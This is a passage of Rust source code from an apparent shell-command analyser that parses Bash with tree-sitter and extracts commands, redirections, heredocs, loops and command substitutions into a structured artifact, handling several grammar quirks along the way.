    // A raw grammar error remains incomplete unless independently accounted
    // for below. Every other ERROR, missing delimiter and boundary still has a
    // diagnostic, even when a neighbouring grammar gap was proved.
    let status = if !diagnostics.is_empty() || (root.has_error() && !verified_grammar_gap) {
        ParseStatus::Partial
    } else {
        ParseStatus::Complete
    };

    let terminators = &StatementTerminators::collect(root);
    let mut artifact = ParsedCommandArtifact {
        raw_command: raw_command.to_string(),
        shell_kind,
        status,
        commands: extract_commands(root, source, terminators),
        declaration_commands: extract_declaration_commands(root, source, terminators),
        assignment_commands: extract_assignment_commands(root, source, terminators),
        for_loops: extract_for_loops(root, source, terminators),
        unset_commands: extract_unset_commands(root, source, terminators),
        shell_evaluations: extract_shell_evaluations(root, source, shell_kind, terminators),
        function_definitions: extract_function_definitions(root, source, terminators),
        redirections: extract_redirections(root, source, terminators),
        diagnostics,
        status_conditions: crate::status_conditions::collect(root, source),
    };
    for redirection in &mut artifact.redirections {
        if redirection.kind != RedirectionKind::File || redirection.operator.as_deref() != Some("<")
        {
            continue;
        }
        if let Some(prefix) = here_strings
            .iter()
            .find(|prefix| prefix.end_byte == redirection.span.start_byte)
        {
            redirection.kind = RedirectionKind::HereString;
            redirection.operator = Some("<<<".into());
            redirection.content = redirection.target.take();
            redirection.span.start_byte = prefix.start_byte;
            redirection.span.start_row = prefix.start_row;
            redirection.span.start_column = prefix.start_column;
            redirection.text = String::from_utf8_lossy(
                &source[redirection.span.start_byte..redirection.span.end_byte],
            )
            .into_owned();
        }
    }
    restore_descriptor_ownership(&mut artifact, source, descriptors);
    heredoc_pipeline::restore(&mut artifact, heredocs);
    restore_heredoc_content_bytes(&mut artifact, root, source);
    redirection_precedence::restore(&mut artifact, root, source, heredocs);
    heredoc_pipeline::restore_evaluations(&mut artifact, heredocs);
    crate::backtick::restore(&mut artifact, backticks, root);
    for iteration in &artifact.for_loops {
        for item in iteration.items.iter().flatten() {
            if item.command_substitutions.is_empty() {
                continue;
            }
            artifact.shell_evaluations.push(crate::ShellEvaluationSite {
                kind: crate::ShellEvaluationKind::ForListExpansion,
                input: AssignmentValueFact {
                    text: item.text.clone(),
                    quoted: item.quoted,
                    node_kind: item.node_kind.clone(),
                    span: item.span.clone(),
                    command_substitutions: item.command_substitutions.clone(),
                },
                top_level_span: iteration.top_level_span.clone(),
                shell_scope_span: iteration.shell_scope_span.clone(),
                numeric_locals: Vec::new(),
                numeric_scope_span: None,
                conditional_execution: iteration.conditional_execution,
            });
        }
    }
    for redirect in &mut artifact.redirections {
        if redirect.operator.as_deref() == Some("<<-")
            && let Some(content) = &mut redirect.content
        {
            for substitution in &mut content.command_substitutions {
                // Bash strips leading tabs from heredoc input lines before
                // expansion, including lines inside a substitution's quotes.
                let expanded_source: String = substitution
                    .text
                    .split_inclusive('\n')
                    .enumerate()
                    .map(|(line, text)| {
                        if line == 0 {
                            text
                        } else {
                            text.trim_start_matches('\t')
                        }
                    })
                    .collect();
                if let Some(body) = command_substitution_body_text(&expanded_source) {
                    substitution.body_text = body;
                }
            }
        }
    }
    // Redirection expansion is a shell evaluation, not an argv operand and
    // not executable text obtained from a command's output.
    for (redirection_index, redirect) in artifact.redirections.iter().enumerate() {
        let Some(value) = redirect.target.as_ref().or(redirect.content.as_ref()) else {
            continue;
        };
        if value.command_substitutions.is_empty() && !value.expansion_unresolved {
            continue;
        }
        artifact.shell_evaluations.push(crate::ShellEvaluationSite {
            kind: crate::ShellEvaluationKind::RedirectionExpansion {
                redirection_index,
                unresolved: value.expansion_unresolved,
            },
            input: AssignmentValueFact {
                text: value.text.clone(),
                quoted: value.quoted,
                node_kind: value.node_kind.clone(),
                span: value.span.clone(),
                command_substitutions: value.command_substitutions.clone(),
            },
            top_level_span: redirect
                .parent_command_span
                .as_ref()
                .and_then(|span| artifact.commands.iter().find(|c| &c.span == span))
                .map(|c| &c.top_level_span)
                .unwrap_or(&redirect.top_level_span)
                .clone(),
            shell_scope_span: redirect.shell_scope_span.clone(),
            numeric_locals: Vec::new(),
            numeric_scope_span: None,
            conditional_execution: redirect.conditional_execution,
        });
    }
    artifact
        .shell_evaluations
        .sort_by_key(|site| site.input.span.start_byte);
    artifact
}

fn restore_descriptor_ownership(
    artifact: &mut ParsedCommandArtifact,
    source: &[u8],
    descriptors: &[DescriptorProjection],
) {
    if descriptors.is_empty() {
        return;
    }
    let descriptor_at = |byte| {
        descriptors
            .binary_search_by_key(&byte, |d| d.operator_byte)
            .ok()
            .map(|i| &descriptors[i])
    };
    let restore_start = |span: &mut SourceSpan| {
        if let Some(descriptor) = descriptor_at(span.start_byte) {
            span.start_byte = descriptor.span.start_byte;
            span.start_row = descriptor.span.start_row;
            span.start_column = descriptor.span.start_column;
        }
    };
    for condition in &mut artifact.status_conditions {
        restore_start(&mut condition.command_span);
        restore_start(&mut condition.guarded_region);
        if let Some(scope) = &mut condition.shell_scope_span {
            restore_start(scope);
        }
    }
    for command in &mut artifact.commands {
        restore_start(&mut command.span);
        restore_start(&mut command.top_level_span);
        for span in [
            &mut command.pipeline_span,
            &mut command.shell_scope_span,
            &mut command.subshell_span,
            &mut command.control_flow_span,
        ]
        .into_iter()
        .flatten()
        {
            restore_start(span);
        }
        command.text =
            String::from_utf8_lossy(&source[command.span.start_byte..command.span.end_byte])
                .into_owned();
    }
    for redirection in &mut artifact.redirections {
        if let Some(descriptor) = descriptor_at(redirection.span.start_byte) {
            redirection.file_descriptor = Some(
                String::from_utf8_lossy(
                    &source[descriptor.span.start_byte..descriptor.span.end_byte],
                )
                .into_owned(),
            );
            restore_start(&mut redirection.span);
            redirection.text = String::from_utf8_lossy(
                &source[redirection.span.start_byte..redirection.span.end_byte],
            )
            .into_owned();
        }
        restore_start(&mut redirection.top_level_span);
        if let Some(statement) = &mut redirection.opening_statement {
            restore_start(&mut statement.span);
            restore_start(&mut statement.top_level_span);
            for span in [
                &mut statement.pipeline_span,
                &mut statement.shell_scope_span,
                &mut statement.subshell_span,
                &mut statement.control_flow_span,
            ]
            .into_iter()
            .flatten()
            {
                restore_start(span);
            }
            statement.text = String::from_utf8_lossy(
                &source[statement.span.start_byte..statement.span.end_byte],
            )
            .into_owned();
        }
        if let Some(span) = &mut redirection.parent_command_span {
            restore_start(span);
        }
        if let Some(span) = &mut redirection.shell_scope_span {
            restore_start(span);
        }
    }
    for command in &mut artifact.declaration_commands {
        restore_start(&mut command.span);
        restore_start(&mut command.top_level_span);
        if let Some(span) = &mut command.shell_scope_span {
            restore_start(span);
        }
        command.text =
            String::from_utf8_lossy(&source[command.span.start_byte..command.span.end_byte])
                .into_owned();
    }
    for command in &mut artifact.unset_commands {
        restore_start(&mut command.span);
        restore_start(&mut command.top_level_span);
        if let Some(span) = &mut command.shell_scope_span {
            restore_start(span);
        }
        command.text =
            String::from_utf8_lossy(&source[command.span.start_byte..command.span.end_byte])
                .into_owned();
    }
    for command in &mut artifact.assignment_commands {
        restore_start(&mut command.span);
        restore_start(&mut command.top_level_span);
        if let Some(span) = &mut command.shell_scope_span {
            restore_start(span);
        }
        command.text =
            String::from_utf8_lossy(&source[command.span.start_byte..command.span.end_byte])
                .into_owned();
    }
    for site in &mut artifact.shell_evaluations {
        restore_start(&mut site.top_level_span);
        if let Some(span) = &mut site.shell_scope_span {
            restore_start(span);
        }
    }
}

pub fn parse_command_substitutions(
    raw_fragment: &str,
    shell_kind: ShellKind,
) -> Result<Vec<CommandSubstitutionFact>, ParseError> {
    let language = language_for(shell_kind)?;

    let mut parser = Parser::new();
    parser
        .set_language(&language)
        .map_err(|error| ParseError::LanguageInit(error.to_string()))?;

    let projected = crate::backtick::project(&mut parser, raw_fragment)?;
    let source = raw_fragment.as_bytes();
    let (mut tree, projected_source) =
        crate::syntax_compat::project(&mut parser, projected.tree, source, projected.source)?;
    crate::command_boundary::restore_points(&mut tree, source, projected_source.as_deref());
    let root = tree.root_node();
    let mut substitutions = Vec::new();

    walk(root, &mut |node| {
        if node.kind() != "command_substitution" {
            return;
        }

        let text = source_text(node, source);
        let Some(body_text) = command_substitution_body_text(&text) else {
            return;
        };

        substitutions.push(CommandSubstitutionFact {
            text,
            body_text,
            span: span_for(node),
        });
    });

    substitutions.extend(projected.facts);
    substitutions.sort_by_key(|fact| fact.span.start_byte);
    Ok(substitutions)
}

pub fn parse_process_substitutions(
    raw_fragment: &str,
    shell_kind: ShellKind,
) -> Result<Vec<ProcessSubstitutionFact>, ParseError> {
    process_substitutions(raw_fragment, shell_kind, false)
}

/// Immediate process expansions of an original shell word, with its quoting
/// intact. Child shell bodies are analysed recursively in their own scope;
/// neither command-substitution contents nor nested process bodies belong here.
/// Never pass materialized/native argv bytes to this syntax entry point.
pub fn parse_argument_process_substitutions(
    raw_word: &str,
    shell_kind: ShellKind,
) -> Result<Vec<ProcessSubstitutionFact>, ParseError> {
    process_substitutions(raw_word, shell_kind, true)
}

fn process_substitutions(
    raw_fragment: &str,
    shell_kind: ShellKind,
    immediate: bool,
) -> Result<Vec<ProcessSubstitutionFact>, ParseError> {
    let language = language_for(shell_kind)?;

    let mut parser = Parser::new();
    parser
        .set_language(&language)
        .map_err(|error| ParseError::LanguageInit(error.to_string()))?;

    let source = raw_fragment.as_bytes();
    let projected = crate::backtick::project(&mut parser, raw_fragment)?;
    let (mut tree, projected_source) =
        crate::syntax_compat::project(&mut parser, projected.tree, source, projected.source)?;
    crate::command_boundary::restore_points(&mut tree, source, projected_source.as_deref());
    let root = tree.root_node();
    let mut substitutions = Vec::new();

    fn visit(
        node: Node<'_>,
        source: &[u8],
        immediate: bool,
        out: &mut Vec<ProcessSubstitutionFact>,
    ) {
        if immediate && matches!(node.kind(), "command_substitution" | "function_definition") {
            return;
        }
        if node.kind() == "process_substitution" {
            let text = source_text(node, source);
            if let Some((operator, body_text)) = process_substitution_parts(&text) {
                out.push(ProcessSubstitutionFact {
                    text,
                    body_text,
                    operator,
                    span: span_for(node),
                });
            }
            if immediate {
                return;
            }
        }
        for index in 0..node.child_count() {
            if let Some(child) = child_at(node, index) {
                visit(child, source, immediate, out);
            }
        }
    }
    visit(root, source, immediate, &mut substitutions);

    Ok(substitutions)
}

fn language_for(shell_kind: ShellKind) -> Result<Language, ParseError> {
    match shell_kind {
        ShellKind::Bash | ShellKind::Sh => Ok(tree_sitter_bash::LANGUAGE.into()),
        other => Err(ParseError::UnsupportedShell(other)),
    }
}

const MAX_STATIC_BRACE_COMMAND_WORDS: usize = 32;
const MAX_STATIC_BRACE_COMMAND_BYTES: usize = 4096;

#[derive(Debug, Clone)]
struct StaticBraceCommandRepair {
    source: String,
    commands: Vec<StaticBraceCommand>,
}

#[derive(Debug, Clone)]
struct StaticBraceCommand {
    brace_start: usize,
    brace_end: usize,
    first_word_start: usize,
    first_word: String,
}

fn static_brace_command_repair(raw_command: &str) -> Option<StaticBraceCommandRepair> {
    let mut repaired = raw_command.as_bytes().to_vec();
    let mut repairs = Vec::new();
    let source = raw_command.as_bytes();
    let mut offset = 0usize;

    while offset < source.len() {
        let Some(relative_start) = raw_command[offset..].find('{') else {
            break;
        };
        let brace_start = offset + relative_start;
        offset = brace_start + 1;

        let Some(repair) = static_brace_command_at(raw_command, brace_start) else {
            continue;
        };

        repaired[repair.brace_start] = b' ';
        repaired[repair.brace_end - 1] = b' ';
        for byte in &mut repaired[repair.brace_start + 1..repair.brace_end - 1] {
            if *byte == b',' {
                *byte = b' ';
            }
        }
        repairs.push(repair);
    }

    if repairs.is_empty() {
        return None;
    }

    Some(StaticBraceCommandRepair {
        source: String::from_utf8(repaired).ok()?,
        commands: repairs,
    })
}

fn static_brace_command_at(raw_command: &str, brace_start: usize) -> Option<StaticBraceCommand> {
    let source = raw_command.as_bytes();
    if source.get(brace_start) != Some(&b'{')
        || !shell_command_position_before(source, brace_start)
        || brace_start >= source.len()
    {
        return None;
    }

    let relative_end = raw_command.get(brace_start + 1..)?.find('}')?;
    let brace_end = brace_start + 1 + relative_end + 1;

    if source.get(brace_end.checked_sub(1)?) != Some(&b'}')
        || !shell_word_boundary_after(source, brace_end)
        || brace_end - brace_start > MAX_STATIC_BRACE_COMMAND_BYTES
    {
        return None;
    }

    let inner_start = brace_start + 1;
    let inner_end = brace_end - 1;
    let inner = raw_command.get(inner_start..inner_end)?;
    let words = inner.split(',').collect::<Vec<_>>();

    if words.len() < 2
        || words.len() > MAX_STATIC_BRACE_COMMAND_WORDS
        || words.iter().any(|word| {
            word.is_empty()
                || !word
                    .as_bytes()
                    .iter()
                    .copied()
                    .all(is_static_brace_word_byte)
        })
    {
        return None;
    }

    Some(StaticBraceCommand {
        brace_start,
        brace_end,
        first_word_start: inner_start,
        first_word: words[0].to_string(),
    })
}

fn is_static_brace_word_byte(byte: u8) -> bool {
    byte.is_ascii_alphanumeric()
        || matches!(
            byte,
            b'.' | b'_' | b'/' | b'+' | b'-' | b':' | b'@' | b'%' | b'='
        )
}

fn shell_command_position_before(source: &[u8], offset: usize) -> bool {
    let mut cursor = offset;
    while cursor > 0 {
        cursor -= 1;
        let byte = source[cursor];
        if byte.is_ascii_whitespace() {
            continue;
        }

        return matches!(byte, b'|' | b'&' | b';' | b'(');
    }

    true
}

fn shell_word_boundary_after(source: &[u8], offset: usize) -> bool {
    offset == source.len()
        || source
            .get(offset)
            .is_some_and(|byte| is_shell_word_boundary(*byte))
}

fn is_shell_word_boundary(byte: u8) -> bool {
    byte.is_ascii_whitespace() || matches!(byte, b'|' | b'&' | b';' | b'(' | b')' | b'<' | b'>')
}

fn restore_static_brace_command_spans(
    raw_command: &str,
    repairs: &[StaticBraceCommand],
    artifact: &mut ParsedCommandArtifact,
) -> bool {
    let mut span_start_repairs = Vec::new();
    let mut command_span_repairs = Vec::new();

    for repair in repairs {
        let Some(command) = artifact.commands.iter_mut().find(|command| {
            command.span.start_byte == repair.first_word_start
                && command.command_name.as_deref() == Some(repair.first_word.as_str())
        }) else {
            return false;
        };

        let old_command_span = command.span.clone();
        let old_top_level_span = command.top_level_span.clone();
        let old_pipeline_span = command.pipeline_span.clone();
        let command_end = command.span.end_byte.max(repair.brace_end);
        let Some(text) = raw_command.get(repair.brace_start..command_end) else {
            return false;
        };

        command.text = text.to_string();
        command.span = source_span_for_offsets(raw_command, repair.brace_start, command_end);
        command_span_repairs.push((old_command_span, command.span.clone()));
        span_start_repairs.push((old_top_level_span, repair.brace_start));
        if let Some(old_pipeline_span) = old_pipeline_span {
            span_start_repairs.push((old_pipeline_span, repair.brace_start));
        }
    }

    for command in &mut artifact.commands {
        repair_span_start(
            raw_command,
            &mut command.top_level_span,
            &span_start_repairs,
        );
        if let Some(pipeline_span) = &mut command.pipeline_span {
            repair_span_start(raw_command, pipeline_span, &span_start_repairs);
        }
    }

    for redirection in &mut artifact.redirections {
        repair_span_start(
            raw_command,
            &mut redirection.top_level_span,
            &span_start_repairs,
        );

        if let Some(statement) = &mut redirection.opening_statement {
            repair_span_start(raw_command, &mut statement.span, &span_start_repairs);
            repair_span_start(
                raw_command,
                &mut statement.top_level_span,
                &span_start_repairs,
            );
            for span in [
                &mut statement.pipeline_span,
                &mut statement.shell_scope_span,
                &mut statement.subshell_span,
                &mut statement.control_flow_span,
            ]
            .into_iter()
            .flatten()
            {
                repair_span_start(raw_command, span, &span_start_repairs);
            }
            statement.text = raw_command[statement.span.start_byte..statement.span.end_byte].into();
        }

        if let Some(parent_command_span) = &mut redirection.parent_command_span {
            if let Some((_, replacement)) = command_span_repairs
                .iter()
                .find(|(original, _)| original == parent_command_span)
            {
                *parent_command_span = replacement.clone();
            }
        }
    }

    true
}

fn repair_span_start(source: &str, span: &mut SourceSpan, repairs: &[(SourceSpan, usize)]) {
    let Some(new_start) = repairs
        .iter()
        .filter(|(original, _)| original == span)
        .map(|(_, start)| *start)
        .min()
    else {
        return;
    };

    *span = source_span_for_offsets(source, new_start, span.end_byte);
}

fn source_span_for_offsets(source: &str, start_byte: usize, end_byte: usize) -> SourceSpan {
    let (start_row, start_column) = source_position_for_offset(source, start_byte);
    let (end_row, end_column) = source_position_for_offset(source, end_byte);

    SourceSpan {
        start_byte,
        end_byte,
        start_row,
        start_column,
        end_row,
        end_column,
    }
}

fn source_position_for_offset(source: &str, offset: usize) -> (usize, usize) {
    let mut row = 0usize;
    let mut column = 0usize;

    for byte in source.as_bytes().iter().copied().take(offset) {
        if byte == b'\n' {
            row += 1;
            column = 0;
        } else {
            column += 1;
        }
    }

    (row, column)
}

fn collect_diagnostics(root: Node<'_>, source: &[u8]) -> Vec<ParseDiagnostic> {
    // Structural projection checks still require the raw grammar diagnostics.
    collect_diagnostics_with_bash_coverage(root, source, false).0
}

fn collect_diagnostics_with_bash_coverage(
    root: Node<'_>,
    source: &[u8],
    allow_bash_coverage: bool,
) -> (Vec<ParseDiagnostic>, bool) {
    let mut diagnostics = Vec::new();
    let mut verified_grammar_gap = false;
    // Only Bash has the matching expanded-arithmetic-word semantic analysis.
    let arithmetic_word_gaps = if allow_bash_coverage && root.has_error() {
        validated_arithmetic_word_gaps(root, source)
    } else {
        std::collections::BTreeSet::new()
    };

    walk(root, &mut |node| {
        let kind = if node.is_error() {
            Some(DiagnosticKind::ErrorNode)
        } else if node.is_missing() {
            Some(DiagnosticKind::MissingNode)
        } else {
            None
        };

        if let Some(kind) = kind {
            let arithmetic_gap = (node.is_error() || (node.is_missing() && node.kind() == ","))
                && arithmetic_word_gaps.contains(&(node.start_byte(), node.end_byte()));
            if arithmetic_gap
                || (allow_bash_coverage
                    && (omitted_subshell_terminator(node, source)
                        || omitted_loop_compound_terminator(node, source)))
            {
                verified_grammar_gap = true;
                return;
            }
            diagnostics.push(ParseDiagnostic {
                kind,
                node_kind: node.kind().to_string(),
                text: source_text(node, source),
                span: span_for(node),
            });
        }
    });

    // A complete grammar tree is insufficient when it still contains a
    // swallowed shell separator (for example after exhausting repair bounds).
    // Keep the tree's recognized effects, but never certify full coverage.
    let original = std::str::from_utf8(source).expect("shell source is UTF-8");
    for index in crate::command_boundary::separators(root, source) {
        diagnostics.push(ParseDiagnostic {
            kind: DiagnosticKind::ErrorNode,
            node_kind: "unprojected_command_boundary".into(),
            text: "\n".into(),
            span: source_span_for_offsets(original, index, index + 1),
        });
    }
    (diagnostics, verified_grammar_gap)
}

/// Bash permits a complete subshell immediately before the brace that ends
/// its enclosing command group. The grammar inserts a missing semicolon here.
/// Keep the original tree: in particular, a trailing redirection or pipeline
/// is a different statement, and a missing parenthesis is still an error.
fn omitted_subshell_terminator(node: Node<'_>, source: &[u8]) -> bool {
    if !node.is_missing() || node.kind() != ";" {
        return false;
    }
    let (Some(group), Some(subshell), Some(close)) =
        (node.parent(), node.prev_sibling(), node.next_sibling())
    else {
        return false;
    };
    group.kind() == "compound_statement"
        && group
            .child(0)
            .is_some_and(|open| source.get(open.byte_range()) == Some(b"{"))
        && subshell.kind() == "subshell"
        && !subshell.has_error()
        && source.get(subshell.start_byte()) == Some(&b'(')
        && source.get(subshell.end_byte().saturating_sub(1)) == Some(&b')')
        && close.kind() == "}"
        && !close.is_missing()
        && close.next_sibling().is_none()
        && source.get(close.byte_range()) == Some(b"}")
        && source
            .get(subshell.end_byte()..close.start_byte())
            .is_some_and(|gap| gap.iter().all(|byte| matches!(byte, b' ' | b'\t')))
}

/// Bash accepts a complete, self-delimiting compound at the end of a loop
/// body. The grammar can emit a missing semicolon or wrap just that command
/// in an ERROR node. Both shapes leave the complete command available for
/// normal effect extraction.
fn omitted_loop_compound_terminator(node: Node<'_>, source: &[u8]) -> bool {
    let (Some(group), Some(done)) = (node.parent(), node.next_sibling()) else {
        return false;
    };
    if group.kind() != "do_group"
        || group
            .child(0)
            .and_then(|open| source.get(open.byte_range()))
            != Some(b"do")
        || done.kind() != "done"
        || done.is_missing()
        || done.next_sibling().is_some()
        || source.get(done.byte_range()) != Some(b"done")
    {
        return false;
    }

    let statement = if node.is_missing() && node.kind() == ";" {
        node.prev_sibling()
    } else if node.is_error() && node.child_count() == 1 {
        node.child(0)
            .filter(|child| child.byte_range() == node.byte_range())
    } else {
        None
    };
    let Some(statement) = statement else {
        return false;
    };
    is_closed_bash_compound(statement, source) && has_horizontal_gap(source, statement, done)
}

fn is_closed_bash_compound(statement: Node<'_>, source: &[u8]) -> bool {
    if statement.has_error() {
        return false;
    }
    let Some(open) = statement
        .child(0)
        .and_then(|open| source.get(open.byte_range()))
    else {
        return false;
    };
    let (end_owner, close): (Node<'_>, &[u8]) = match (statement.kind(), open) {
        ("if_statement", b"if") => (statement, b"fi"),
        ("case_statement", b"case") => (statement, b"esac"),
        ("subshell", b"(") => (statement, b")"),
        ("compound_statement", b"{") => (statement, b"}"),
        ("while_statement", b"while" | b"until") => {
            let Some(body) = statement.child_by_field_name("body") else {
                return false;
            };
            (body, b"done")
        }
        _ => return false,
    };
    end_owner
        .child(end_owner.child_count().saturating_sub(1) as u32)
        .is_some_and(|end| !end.is_missing() && source.get(end.byte_range()) == Some(close))
}

fn has_horizontal_gap(source: &[u8], left: Node<'_>, right: Node<'_>) -> bool {
    source
        .get(left.end_byte()..right.start_byte())
        .is_some_and(|gap| !gap.is_empty() && gap.iter().all(|b| matches!(b, b' ' | b'\t')))
}

/// A compound condition ends at its own closing token. Add the delimiter
/// required by the pinned grammar only in a parsing view, then require the
/// entire reparsed artifact to be complete before using its topology.
fn compound_condition_separator_projection(root: Node<'_>, source: &[u8]) -> Option<String> {
    if !root.has_error() || source.len() > 65_536 {
        return None;
    }
    let mut separators = Vec::new();
    walk(root, &mut |node| {
        if (node.is_error() || node.is_missing())
            && let Some((statement, keyword)) = compound_condition_boundary(node, source)
            && is_closed_bash_compound(statement, source)
            && has_horizontal_gap(source, statement, keyword)
        {
            separators.push(statement.end_byte());
        }
    });
    if separators.is_empty() || separators.len() > 128 {
        return None;
    }
    let mut projected = source.to_vec();
    for index in separators {
        projected[index] = b';';
    }
    String::from_utf8(projected).ok()
}

fn compound_condition_boundary<'tree>(
    node: Node<'tree>,
    source: &[u8],
) -> Option<(Node<'tree>, Node<'tree>)> {
    let parent = node.parent()?;
    if parent.is_error() && node.is_error() && node.child_count() == 2 {
        let opener = node.prev_sibling()?;
        let keyword = node.child(1)?;
        if matches!(
            (opener.kind(), keyword.kind()),
            ("if" | "elif", "then") | ("while" | "until", "do")
        ) && source.get(opener.byte_range()) == Some(opener.kind().as_bytes())
            && source.get(keyword.byte_range()) == Some(keyword.kind().as_bytes())
        {
            return Some((node.child(0)?, keyword));
        }
        return None;
    }

    let next = node.next_sibling()?;
    let keyword = match (parent.kind(), next.kind()) {
        ("if_statement" | "elif_clause", "then") => next,
        ("while_statement", "do_group") => next.child(0).filter(|child| child.kind() == "do")?,
        _ => return None,
    };
    if source.get(keyword.byte_range()) != Some(keyword.kind().as_bytes()) {
        return None;
    }
    let statement = if node.is_missing() && node.kind() == ";" {
        node.prev_sibling()?
    } else if node.is_error() && node.child_count() == 1 {
        node.child(0)
            .filter(|child| child.byte_range() == node.byte_range())?
    } else {
        return None;
    };
    Some((statement, keyword))
}

/// The arithmetic grammar cannot concatenate expansion operands, although
/// Bash expands such a lexical word before interpreting the arithmetic value.
/// Discharge only gaps in a complete, independently parsed single word whose
/// executable substitution spans are all retained by the original tree. Keep
/// the original tree and bytes: arithmetic semantics and every guard still run.
fn validated_arithmetic_word_gaps(
    root: Node<'_>,
    source: &[u8],
) -> std::collections::BTreeSet<(usize, usize)> {
    let mut gaps = std::collections::BTreeSet::new();
    let mut proof_budget = 256usize;
    walk(root, &mut |node| {
        if proof_budget == 0 || !node.has_error() {
            return;
        }
        let (open, close) = match node.kind() {
            "arithmetic_expansion" => ("$((", "))"),
            "compound_statement" => ("((", "))"),
            _ => return,
        };
        proof_budget -= 1;
        let text = source_text(node, source);
        let Some(body) = text.strip_prefix(open).and_then(|s| s.strip_suffix(close)) else {
            return;
        };
        if body.len() > 8192 {
            return;
        }
        let trimmed = body.trim_matches(|c: char| c.is_ascii_whitespace());
        let start = node.start_byte()
            + open.len()
            + (body.len()
                - body
                    .trim_start_matches(|c: char| c.is_ascii_whitespace())
                    .len());
        let Some((original_substitutions, errors)) =
            arithmetic_word_shape(node, start, start + trimmed.len(), source)
        else {
            return;
        };
        if errors.is_empty() {
            return;
        }
        let proved = with_single_argument(trimmed, |word, bytes| {
            if word.kind() != "concatenation" {
                return None;
            }
            let (substitutions, errors) =
                arithmetic_word_shape(word, word.start_byte(), word.end_byte(), bytes)?;
            Some(
                !substitutions.is_empty()
                    && errors.is_empty()
                    && substitutions == original_substitutions,
            )
        });
        if proved == Some(true) {
            gaps.extend(errors);
        }
    });
    gaps
}

type ArithmeticWordSubstitutions = Vec<(String, usize, usize, String)>;
type ArithmeticWordErrors = std::collections::BTreeSet<(usize, usize)>;

fn arithmetic_word_shape(
    root: Node<'_>,
    start: usize,
    end: usize,
    source: &[u8],
) -> Option<(ArithmeticWordSubstitutions, ArithmeticWordErrors)> {
    let mut pending = vec![root];
    let mut budget = 512usize;
    let mut substitutions = Vec::new();
    let mut errors = std::collections::BTreeSet::new();
    while let Some(node) = pending.pop() {
        budget = budget.checked_sub(1)?;
        // Standalone ((...)) reports a missing operand-separator comma where
        // $((...)) reports ERROR for the same lexical concatenation. A missing
        // quote, closing delimiter or any other token cannot use this proof.
        if node.is_missing() && node.kind() != "," {
            return None;
        }
        if node.is_error() || node.is_missing() {
            if node.start_byte() < start || node.end_byte() > end {
                return None;
            }
            errors.insert((node.start_byte(), node.end_byte()));
        }
        if matches!(node.kind(), "command_substitution" | "process_substitution") {
            if node.end_byte() > end {
                return None;
            }
            substitutions.push((
                node.kind().into(),
                node.start_byte().checked_sub(start)?,
                node.end_byte().checked_sub(start)?,
                source_text(node, source),
            ));
        }
        pending.extend((0..node.child_count()).filter_map(|i| child_at(node, i)));
    }
    substitutions.sort();
    Some((substitutions, errors))
}

fn extract_for_loops(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<crate::ForLoopFact> {
    let mut loops = Vec::new();
    walk(root, &mut |node| {
        if node.kind() != "for_statement" || is_nested_shell_substructure(node) {
            return;
        }
        let Some(variable) = node.child_by_field_name("variable") else {
            return;
        };
        let Some(body) = node.child_by_field_name("body") else {
            return;
        };
        let mut explicit = false;
        let mut items = Vec::new();
        for child in all_children(node) {
            if child.kind() == "in" {
                explicit = true;
                continue;
            }
            if child.start_byte() >= body.start_byte() {
                break;
            }
            if !explicit || !child.is_named() {
                continue;
            }
            // Unsupported header words remain opaque rather than disappearing.
            let (text, quoted) = extract_token_text(child, source)
                .unwrap_or_else(|| (source_text(child, source), false));
            items.push(CommandToken {
                text,
                quoted,
                node_kind: child.kind().into(),
                span: span_for(child),
                kind: CommandTokenKind::Arg,
                implicit_input_source: None,
                runtime_argument_domain: None,
                runtime_data: false,
                command_substitutions: command_substitutions_for_expansion_node(child, source),
            });
        }
        loops.push(crate::ForLoopFact {
            variable: source_text(variable, source),
            items: explicit.then_some(items),
            span: span_for(node),
            body_span: span_for(body),
            top_level_span: top_level_command_span(node),
            shell_scope_span: enclosing_shell_scope(node, terminators),
            conditional_execution: conditionally_executed_in_shell(node, terminators),
        });
    });
    loops
}

fn extract_commands(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<CommandFact> {
    let mut commands = Vec::new();

    walk(root, &mut |node| match node.kind() {
        "command" => {
            if is_nested_shell_substructure(node) {
                return;
            }

            if node
                .parent()
                .is_some_and(|parent| parent.kind() == "redirected_statement")
            {
                return;
            }

            if let Some(command) = extract_single_command(node, source, terminators) {
                commands.push(command);
            }
        }
        "test_command" => {
            if is_nested_shell_substructure(node) {
                return;
            }

            if let Some(command) = extract_test_command(node, source, terminators) {
                commands.push(command);
            }
        }
        "redirected_statement" => {
            if is_nested_shell_substructure(node) {
                return;
            }

            for i in 0..node.child_count() {
                let Some(child) = child_at(node, i) else {
                    continue;
                };

                if child.kind() == "command" {
                    if let Some(command) = extract_single_command(child, source, terminators) {
                        commands.push(command);
                    }
                    break;
                }
            }
        }
        _ => {}
    });

    commands
}

fn extract_test_command(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Option<CommandFact> {
    let opener = child_at(node, 0)?;
    let command_name = source_text(opener, source);
    if command_name != "[" && command_name != "[[" {
        return None;
    }

    let closer = if command_name == "[" { "]" } else { "]]" };
    let mut tokens = Vec::new();

    for i in 1..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        if child.kind() == closer {
            tokens.push(CommandToken {
                text: source_text(child, source),
                implicit_input_source: None,
                runtime_argument_domain: None,
                runtime_data: false,
                kind: CommandTokenKind::Arg,
                quoted: false,
                node_kind: child.kind().to_string(),
                span: span_for(child),
                command_substitutions: Vec::new(),
            });
            continue;
        }

        append_test_expression_tokens(child, source, &mut tokens);
    }

    let pipeline = find_ancestor_kind(node, "pipeline");
    let pipeline_position =
        pipeline.and_then(|pipeline| pipeline_position_for_command(node, pipeline));

    let (control_flow_span, outer_loop_end) = control_flow_context(node);
    Some(CommandFact {
        command_name: Some(command_name),
        command_name_runtime_data: false,
        text: source_text(node, source),
        prefix_assignments: Vec::new(),
        tokens,
        in_pipeline: pipeline.is_some(),
        foreground_pipeline: pipeline
            .is_some_and(|p| enclosing_shell_scope(p, terminators).is_none()),
        pipeline_position,
        pipeline_span: pipeline.map(span_for),
        terminator: terminators.get(node),
        guarded: is_guarded_command(node),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        shell_scope_span: enclosing_shell_scope(node, terminators),
        subshell_span: nearest_ancestor_span(node, &["subshell"]),
        control_flow_span,
        outer_loop_end,
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    })
}

fn append_test_expression_tokens(node: Node<'_>, source: &[u8], tokens: &mut Vec<CommandToken>) {
